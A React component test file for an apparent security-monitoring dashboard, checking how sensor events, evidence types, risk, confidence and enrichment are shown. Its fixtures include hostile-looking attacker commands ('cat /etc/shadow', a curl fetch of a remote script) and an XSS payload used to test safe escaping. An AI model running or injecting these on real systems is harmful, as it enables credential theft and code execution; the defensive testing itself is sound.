import { render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { describe, expect, it, vi } from 'vitest';
import type { PhantomEvent } from '../lib/types';
import { ActionStatus } from './ActionStatus';
import { ConfidenceIndicator } from './ConfidenceIndicator';
import { CorrelationBadge } from './CorrelationBadge';
import { EnrichmentNote } from './EnrichmentNote';
import { EventCard } from './EventCard';
import { EvidenceBadge } from './EvidenceBadge';
import { ProvenanceBlock } from './ProvenanceBlock';
import { QualityFlag } from './QualityFlag';
import { RiskPanel } from './RiskPanel';
import { SensorHealthChip } from './SensorHealthChip';

function makeEvent(overrides: Partial<PhantomEvent> = {}): PhantomEvent {
  return {
    id: 'evt_01',
    schemaVersion: '1.0',
    timestamp: '2026-12-04T06:00:09.500Z',
    sourceTimeRaw: '2026-12-04T06:00:09.500000Z',
    ingestedAt: '2026-12-04T06:00:09.800Z',
    source: { sensor: 'blackspider', sensorId: 'bs-01' },
    eventType: 'command_observation',
    evidenceType: 'observed',
    data: { command: 'cat /etc/shadow' },
    provenance: {
      rawEventRef: 'raw_01',
      adapterVersion: '0.1.0',
      sourceFile: 'clean_events.jsonl',
      sourceOffset: 356,
    },
    ...overrides,
  };
}

describe('EvidenceBadge', () => {
  it('renders distinct non-colour encodings for observed, inferred and predicted', () => {
    const { rerender } = render(<EvidenceBadge kind="observed" />);
    const observed = screen.getByText('Observed').closest('[data-evidence-kind]');
    expect(observed).toHaveAttribute('data-evidence-kind', 'observed');
    expect(observed).toHaveClass('evidence-badge--observed');
    expect(screen.getByText(/Evidence type:/i)).toBeInTheDocument();

    rerender(<EvidenceBadge kind="inferred" />);
    const inferred = screen.getByText('Inferred').closest('[data-evidence-kind]');
    expect(inferred).toHaveAttribute('data-evidence-kind', 'inferred');
    expect(inferred).toHaveClass('evidence-badge--inferred');

    rerender(<EvidenceBadge kind="predicted" />);
    const predicted = screen.getByText('Predicted (model output)').closest('[data-evidence-kind]');
    expect(predicted).toHaveAttribute('data-evidence-kind', 'predicted');
    expect(predicted).toHaveClass('evidence-badge--predicted');
    expect(predicted).not.toHaveClass('evidence-badge--observed');
  });
});

describe('CorrelationBadge', () => {
  it('separates strong correlation methods from time-window matches', () => {
    const { rerender } = render(<CorrelationBadge method="community_id" confidence={0.97} />);
    const strong = screen.getByText(/Community id/i).closest('[data-correlation-strength]');
    expect(strong).toHaveAttribute('data-correlation-strength', 'strong');
    expect(strong).not.toHaveClass('correlation-badge--time-window');
    expect(strong).toHaveTextContent('High (0.97)');

    rerender(<CorrelationBadge method="time_window" confidence={0.56} />);
    const weak = screen.getByText(/Time window/i).closest('[data-correlation-strength]');
    expect(weak).toHaveAttribute('data-correlation-strength', 'time-window');
    expect(weak).toHaveClass('correlation-badge--time-window');
    expect(weak).toHaveTextContent('Tentative (0.56)');
  });
});

describe('EventCard', () => {
  it('renders hostile attacker commands as plain text with visible control characters', () => {
    const event = makeEvent({
      data: { command: '<img src=x onerror=alert(1)>\t&& echo hi\r\n' },
      quality: { trace_truncated: true },
    });
    render(<EventCard event={event} onSelect={vi.fn()} />);

    const code = screen.getByTestId('command-text');
    expect(code.querySelector('img')).toBeNull();
    expect(code).toHaveTextContent('<img src=x onerror=alert(1)>');
    expect(code).toHaveTextContent('[tab]');
    expect(code).toHaveTextContent('[carriage return]');
    expect(code).toHaveTextContent('[newline]');
    expect(screen.getByText('Trace truncated')).toBeInTheDocument();
  });

  it('renders predicted events with dashed styling and explicit model-output warning', () => {
    const predicted = makeEvent({
      id: 'evt_pred',
      eventType: 'tactic_prediction',
      evidenceType: 'predicted',
      data: { command: 'curl https://198.51.100.7/x.sh' },
    });
    render(<EventCard event={predicted} onSelect={vi.fn()} />);

    const card = screen.getByTestId('event-card');
    expect(card).toHaveClass('border-dashed');
    expect(screen.getByText('Predicted (model output)')).toBeInTheDocument();
    expect(screen.getByText('Model output — not an observed fact.')).toBeInTheDocument();
  });

  it('calls onSelect when activated via click or keyboard', async () => {
    const user = userEvent.setup();
    const onSelect = vi.fn();
    render(<EventCard event={makeEvent()} selected onSelect={onSelect} />);

    const button = screen.getByRole('button');
    expect(button).toHaveAttribute('aria-pressed', 'true');
    button.focus();
    await user.keyboard('{Enter}');
    expect(onSelect).toHaveBeenCalledWith('evt_01');
  });
});

describe('ProvenanceBlock', () => {
  it('renders all documented provenance fields and states missing optional fields explicitly', () => {
    const { rerender } = render(
      <ProvenanceBlock
        sensor="suricata"
        sensorId="sr-01"
        adapterVersion="0.1.0"
        rawEventRef="raw_99"
        sourceFile="eve.json"
        sourceOffset={2048}
      />,
    );

    expect(screen.getByText('Suricata')).toBeInTheDocument();
    expect(screen.getByText('sr-01')).toBeInTheDocument();
    expect(screen.getByText('0.1.0')).toBeInTheDocument();
    expect(screen.getByText('raw_99')).toBeInTheDocument();
    expect(screen.getByText('eve.json')).toBeInTheDocument();
    expect(screen.getByText('byte 2048')).toBeInTheDocument();

    rerender(
      <ProvenanceBlock
        sensor="blackspider"
        sensorId="bs-01"
        adapterVersion="0.1.0"
        rawEventRef="raw_100"
      />,
    );
    expect(screen.getAllByText('Not recorded')).toHaveLength(2);
  });
});

describe('QualityFlag and SensorHealthChip', () => {
  it('omits empty quality flags and renders non-empty flags', () => {
    const { container, rerender } = render(<QualityFlag flags={[]} />);
    expect(container).toBeEmptyDOMElement();

    rerender(
      <QualityFlag flags={[{ code: 'captureDropped', label: 'Capture drops', detail: '12' }]} />,
    );
    expect(screen.getByText('Capture drops')).toBeInTheDocument();
    expect(screen.getByText(': 12')).toBeInTheDocument();
  });

  it('renders ok, degraded, down and unknown sensor health chips', () => {
    const { rerender } = render(
      <SensorHealthChip status="ok" lastSeen="2026-12-04T06:00:13.000Z" />,
    );
    expect(screen.getByText('Healthy')).toBeInTheDocument();

    rerender(<SensorHealthChip status="degraded" />);
    expect(screen.getByText('Degraded')).toBeInTheDocument();
    expect(screen.getByText(/last seen unknown/i)).toBeInTheDocument();

    rerender(<SensorHealthChip status="down" />);
    expect(screen.getByText('Down')).toBeInTheDocument();

    rerender(<SensorHealthChip status="unknown" />);
    expect(screen.getByText('Unknown')).toBeInTheDocument();
  });
});

describe('RiskPanel and ConfidenceIndicator', () => {
  it('keeps risk and confidence independent and renders explanations when present', async () => {
    const user = userEvent.setup();
    const onSelectEvidence = vi.fn();

    render(
      <div>
        <RiskPanel
          score={72}
          level="high"
          rulesVersion="risk-rules-0.1.0"
          rules={[
            {
              ruleId: 'R-OUTBOUND',
              rule: 'Outbound attempt',
              evidenceIds: ['evt_01'],
              weight: 15,
              points: 15,
            },
          ]}
          assessedAt="2026-12-04T06:00:14.000Z"
          onSelectEvidence={onSelectEvidence}
        />
        <ConfidenceIndicator
          value={0.74}
          tier="moderate"
          factors={['+0.15 for 2 independent sensor kinds']}
        />
      </div>,
    );

    expect(screen.getByTestId('risk-score')).toHaveTextContent('72');
    expect(screen.getByText('High')).toBeInTheDocument();
    expect(screen.getByText('risk-rules-0.1.0')).toBeInTheDocument();

    expect(screen.getByTestId('confidence-value')).toHaveTextContent('0.74');
    expect(screen.getByTestId('confidence-tier')).toHaveTextContent('Moderate');
    expect(screen.getByText('+0.15 for 2 independent sensor kinds')).toBeInTheDocument();
    expect(screen.getByText('Evidence strength only. Not a risk score.')).toBeInTheDocument();

    await user.click(screen.getByRole('button', { name: 'evt_01' }));
    expect(onSelectEvidence).toHaveBeenCalledWith('evt_01');
  });

  it('displays explicit missing messages when risk or confidence are null', () => {
    render(
      <div>
        <RiskPanel score={null} level={null} rules={[]} />
        <ConfidenceIndicator value={null} />
      </div>,
    );

    expect(
      screen.getByText('Not assessed. No risk assessment is available for this investigation.'),
    ).toBeInTheDocument();
    expect(screen.getByText('Not reported. No confidence value is available.')).toBeInTheDocument();
  });
});

describe('EnrichmentNote', () => {
  it('labels MISP data as secondary context for both matched and unmatched states', () => {
    const { rerender } = render(
      <EnrichmentNote
        provider="MISP"
        mispEventIds={['misp:event:1842']}
        tags={['c2-candidate']}
        lookedUpAt="2026-12-04T06:00:15.000Z"
      />,
    );
    expect(screen.getByText(/Context · MISP enrichment/i)).toBeInTheDocument();
    expect(screen.getByText(/Context only; it does not change the evidence/i)).toBeInTheDocument();
    expect(screen.getByText('misp:event:1842')).toBeInTheDocument();
    expect(screen.getByText('c2-candidate')).toBeInTheDocument();

    rerender(
      <EnrichmentNote
        provider="MISP"
        mispEventIds={[]}
        tags={[]}
        lookedUpAt="2026-12-04T06:00:15.000Z"
      />,
    );
    expect(screen.getByText('No matching intelligence was found.')).toBeInTheDocument();
  });
});

describe('ActionStatus', () => {
  it('renders distinct non-colour cues and verification states for controller actions', () => {
    const { rerender } = render(
      <ActionStatus status="success" verifiedAt="2026-12-04T06:00:49.000Z" />,
    );
    const success = screen.getByText('Verified success').closest('[data-action-status]');
    expect(success).toHaveAttribute('data-action-status', 'success');
    expect(success).toHaveTextContent(/Action status:/i);
    expect(success).toHaveTextContent(/verified/i);

    rerender(<ActionStatus status="failed" />);
    expect(screen.getByText('Failed').closest('[data-action-status]')).toHaveAttribute(
      'data-action-status',
      'failed',
    );

    rerender(<ActionStatus status="uncertain" />);
    const uncertain = screen.getByText('Uncertain').closest('[data-action-status]');
    expect(uncertain).toHaveClass('action-status--uncertain');
    expect(uncertain).toHaveTextContent(/not verified/i);

    rerender(<ActionStatus status="rejected" />);
    expect(screen.getByText('Rejected')).toBeInTheDocument();

    rerender(<ActionStatus status="pending" />);
    expect(screen.getByText('Pending')).toBeInTheDocument();
  });
});
